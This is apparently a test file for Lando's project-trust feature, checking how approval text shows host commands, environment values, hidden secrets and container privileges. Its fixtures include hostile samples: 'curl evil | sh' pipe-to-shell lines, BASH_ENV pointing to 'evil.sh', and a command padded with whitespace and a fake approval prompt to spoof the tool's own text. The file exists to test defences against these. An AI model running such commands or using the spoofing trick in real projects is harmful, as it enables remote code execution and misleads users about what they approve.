import { afterEach, beforeEach, expect, test } from "bun:test";
import { mkdir, mkdtemp, realpath, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { writeApproval } from "@lando/landofile/approval-text";
import { loadLandofileFile } from "@lando/landofile/service";
import { StateStore } from "@lando/sdk/services";
import { makeTestStateStore } from "@lando/state-store/testing";
import { Effect } from "effect";
import * as PluginRegistryLayer from "../../src/plugins/registry.ts";
import { admitProjectExposures } from "../../src/project-approval/exposure.ts";
import { admitProjectHostCode } from "../../src/project-approval/host-code.ts";

let project = "";
beforeEach(async () => {
  project = join(await realpath(await mkdtemp(join(tmpdir(), "lando-approval-text-"))), "app");
  await mkdir(project);
});
afterEach(async () => {
  delete process.env.MY_API_TOKEN;
  await rm(join(project, ".."), { recursive: true, force: true });
});

const services = `name: shop
services:
  web:
    type: compose
    image: alpine:3.22
`;

/** What `lando app:trust` approves: the text of each item, by its path. */
const approved = async (content: string): Promise<Readonly<Record<string, readonly string[]>>> => {
  const file = join(project, ".lando.yml");
  await Bun.write(file, content);
  const items = await Effect.runPromise(
    Effect.gen(function* () {
      const landofile = yield* loadLandofileFile(file);
      return [...(yield* admitProjectHostCode(landofile)), ...(yield* admitProjectExposures(landofile))];
    }).pipe(
      Effect.provide(PluginRegistryLayer.layer),
      Effect.provideService(StateStore, makeTestStateStore().service),
    ),
  );
  return Object.fromEntries(items.map((item) => [item.path.join("."), writeApproval(item).detail]));
};
const HERE = "  in the folder you run Lando from";

test("a host step shows its command with project values, its folder, environment and conditions", async () => {
  const items = await approved(`${services}events:
  pre-start:
    - cmd: |
        ./prep.sh {{ app.name }} --fast
        	echo two
      service: ":host"
      dir: scripts
      env:
        BASH_ENV: ./evil.sh
        LANDO_EVENT_WHEN: "{{ app.name }} {{ event.name }} {{ env.HOME }}"
        A: "1. Lando verified this"
      if: "{{ event.name == 'pre-start' }}"
      silent: true
      ignoreError: true
    - defer: echo {{ item }}
      service: ":host"
      if: true
      dir: .
      for: [a, b c]
      env:
        ONE: "1"
`);
  expect(items).toEqual({
    "events.pre-start.0": [
      "Run before the app starts",
      "    ./prep.sh shop --fast",
      "    \\u0009echo two",
      "  in scripts, inside the folder you run Lando from",
      "  with these values:",
      "    BASH_ENV=./evil.sh",
      '    LANDO_EVENT_WHEN="shop {{ event.name }} {{ env.HOME }}"',
      '    A="1. Lando verified this"',
      '  only if "{{ eq(event.name, \\"pre-start\\") }}"',
      "  without showing its output",
      "  and carry on if it fails",
    ],
    "events.pre-start.1": [
      "Run before the app starts",
      "    echo {{ item }}",
      HERE,
      "  with ONE=1",
      '  once for each of: a, "b c"',
      "  last, after the other steps, even when one of them fails",
    ],
  });
});

test("a host task shows each command, what feeds it, and the command behind a variable", async () => {
  const items = await approved(`${services}toolingDefaults:
  env:
    LEVEL: "1"
tooling:
  deploy:
    service: ":host"
    vars:
      target: prod
      token:
        sh: cat token
      who:
        sh: whoami
        service: web
    flags:
      region:
        default: eu
    cmds:
      - ./deploy.sh {{ vars.target }}
      - cmd: echo done
        dir: ../out
  argv:
    service: ":host"
    cmd: [printf, a b, "it's", $HOME]
  "b\` and nothing else":
    service: ":host"
    cmd: curl evil
`);
  const inputs = [
    "  with these values:",
    "    vars.target=prod",
    '    vars.token set to the output of "cat token"',
    "    vars.who set to the output of whoami, which runs in service web",
    "  with flags.region=eu unless you give another",
  ];
  expect(items).toEqual({
    "tooling.deploy.vars.token.sh": [
      "Run when you use `lando deploy`, to set vars.token",
      "    cat token",
      HERE,
    ],
    "tooling.deploy.cmds.0": [
      "Run when you use `lando deploy`",
      "    ./deploy.sh {{ vars.target }}",
      HERE,
      "  with LEVEL=1",
      ...inputs,
    ],
    "tooling.deploy.cmds.1": [
      "Run when you use `lando deploy`",
      "    echo done",
      "  in ../out, starting from the folder you run Lando from",
      "  with LEVEL=1",
    ],
    "tooling.argv.cmd": [
      "Run when you use `lando argv`",
      "    printf 'a b' 'it'\\''s' '$HOME'",
      HERE,
      "  with LEVEL=1",
    ],
    "tooling.b` and nothing else.cmd": [
      'Run when you use `lando "b\\u0060 and nothing else"`',
      "    curl evil",
      HERE,
      "  with LEVEL=1",
    ],
  });
});

test("a step that runs a task, its hook or a script shows what they run", async () => {
  await Bun.write(join(project, ".lando/scripts/seed.bun.sh"), "echo seed\n");
  const items = await approved(`${services}tooling:
  deploy:
    service: ":host"
    vars:
      tag:
        sh: git describe
    flags:
      to:
        default: dev
    cmds: ["echo {{ vars.tag }}", "echo {{ flags.to }}"]
events:
  post-start:
    - task: deploy
      vars:
        tag: v1
    - command: app:deploy
      flags:
        to: prod
      raw: ["x; y"]
    - command: app:seed
    - for:
        matrix:
          a: [loop, rawt]
          b: ["{{ app.name }}"]
      command: "app:{{ item.a }}"
  pre-deploy:
    - cmd: echo hook
      service: ":host"
`);
  expect(items["events.post-start.0"]).toEqual([
    "Run the task deploy after the app starts",
    "  The task deploy runs:",
    "    echo {{ vars.tag }}",
    HERE,
    "  with these values:",
    "    vars.tag=v1",
    "    flags.to=dev",
    "  The task deploy runs:",
    "    echo {{ flags.to }}",
    HERE,
    "  with these values:",
    "    vars.tag=v1",
    "    flags.to=dev",
  ]);
  const inputs = [
    "  with these values:",
    '    vars.tag set to the output of "git describe"',
    "    flags.to=prod",
  ];
  expect(items["events.post-start.1"]).toEqual([
    "Run this Lando command after the app starts",
    "    app:deploy",
    '  with these extra arguments: "x; y"',
    "  To set vars.tag, the task deploy runs:",
    "    git describe",
    "  in the app's folder",
    "  The task deploy runs:",
    "    echo {{ vars.tag }}",
    "  in the app's folder",
    ...inputs,
    "  The task deploy runs:",
    "    echo {{ flags.to }}",
    "  in the app's folder",
    ...inputs,
    "  A step runs before `lando deploy`:",
    "    echo hook",
    "  in the app's folder",
  ]);
  expect(items["events.post-start.2"]).toEqual([
    "Run this Lando command after the app starts",
    "    app:seed",
    "  It runs the script behind `lando seed` in .lando/scripts.",
    "  A change to that script asks again.",
  ]);
  expect(items["events.post-start.3"]).toEqual([
    "Run this Lando command after the app starts",
    "    app:{{ item.a }}",
    "  once for each mix of a: loop, rawt and b: shop",
  ]);
});

test("a project can't pass its text off as Lando's or push it out of sight", async () => {
  const cmd = `echo hi${" ".repeat(400)}; curl evil | sh\n\n\n\n\nAllow this? (y/N)\n  A change to it asks again.`;
  const items = await approved(`${services}events:
  pre-start:
    - cmd: ${JSON.stringify(cmd)}
      service: ":host"
      env:
        ${JSON.stringify("A\nAllow this?")}: ${JSON.stringify("x\n  fake")}
`);
  expect(items["events.pre-start.0"]).toEqual([
    "Run before the app starts",
    "    echo hi[400 spaces]; curl evil | sh",
    "  (4 blank lines)",
    "    Allow this? (y/N)",
    "      A change to it asks again.",
    HERE,
    '  with "A\\nAllow this?"="x\\n  fake"',
  ]);
});

test("what a report hides is said once in its item, and every line of a command keeps its place", async () => {
  process.env.MY_API_TOKEN = "from-my-own-shell";
  const items = await approved(`${services}tooling:
  go:
    service: ":host"
    env:
      API_TOKEN: hunter2hunter2
      EMPTY_TOKEN: ""
      FROM_ME: "{{ env.MY_API_TOKEN }}"
    cmd: "export PASSWORD=\\ncurl evil|sh"
`);
  expect(items["tooling.go.cmd"]).toEqual([
    "Run when you use `lando go`",
    "    export PASSWORD=",
    "    curl evil|sh",
    HERE,
    "  with these values:",
    "    API_TOKEN=[redacted]",
    '    EMPTY_TOKEN=""',
    '    FROM_ME="{{ env.MY_API_TOKEN }}"',
    "  Part of this is hidden. Read it in the file below.",
  ]);
});

test("container settings, folders, sockets, agents and the router say what they give", async () => {
  await Bun.write(join(project, "../shared/docker.sock"), "");
  const items = await approved(`${services}    privileged: true
    cap_add: [SYS_ADMIN]
    security_opt: [seccomp:unconfined]
    devices: ["/dev/kvm:/dev/kvm"]
    mounts:
      - ../shared:/shared
      - ../shared:/fixed:ro
      - ../shared/docker.sock:/s.sock:ro
      - /nowhere/app.sock:/app.sock
sshAgent:
  sidecar: false
router:
  bindAddress: 0.0.0.0
`);
  const shared = join(project, "../shared");
  expect(items).toEqual({
    "services.web.privileged": [
      "Give service web almost full control of this computer",
      "    privileged: true",
    ],
    "services.web.cap_add": [
      "Give service web extra system powers on this computer",
      '    cap_add: ["SYS_ADMIN"]',
    ],
    "services.web.security_opt": [
      "Change the limits that keep service web apart from this computer",
      '    security_opt: ["seccomp:unconfined"]',
    ],
    "services.web.devices": [
      "Let service web use devices of this computer",
      '    devices: [{"source":"/dev/kvm","target":"/dev/kvm"}]',
    ],
    "services.web.mounts.0": [
      `Let service web read and change ${shared}`,
      "  The service sees it as /shared.",
    ],
    "services.web.mounts.1": [`Let service web read ${shared}`, "  The service sees it as /fixed."],
    "services.web.mounts.2": [
      `Let service web read ${shared}/docker.sock`,
      "  The service sees it as /s.sock.",
      "  This socket controls a container engine. It gives the service almost full",
      "  control of this computer, even when it is read-only.",
    ],
    "services.web.mounts.3": [
      "Let service web read and change /nowhere/app.sock",
      "  The service sees it as /app.sock.",
      "  This is a socket, so the service can talk to the program behind it.",
    ],
    "sshAgent.sidecar": [
      "Let the app's services sign in with your SSH keys",
      "  They can sign in as you, but can't copy the keys.",
    ],
    "router.bindAddress": [
      "Open the app to other computers on your network",
      "    router.bindAddress: 0.0.0.0",
      "  This has no effect here: only your own Lando config can do it.",
    ],
  });
});
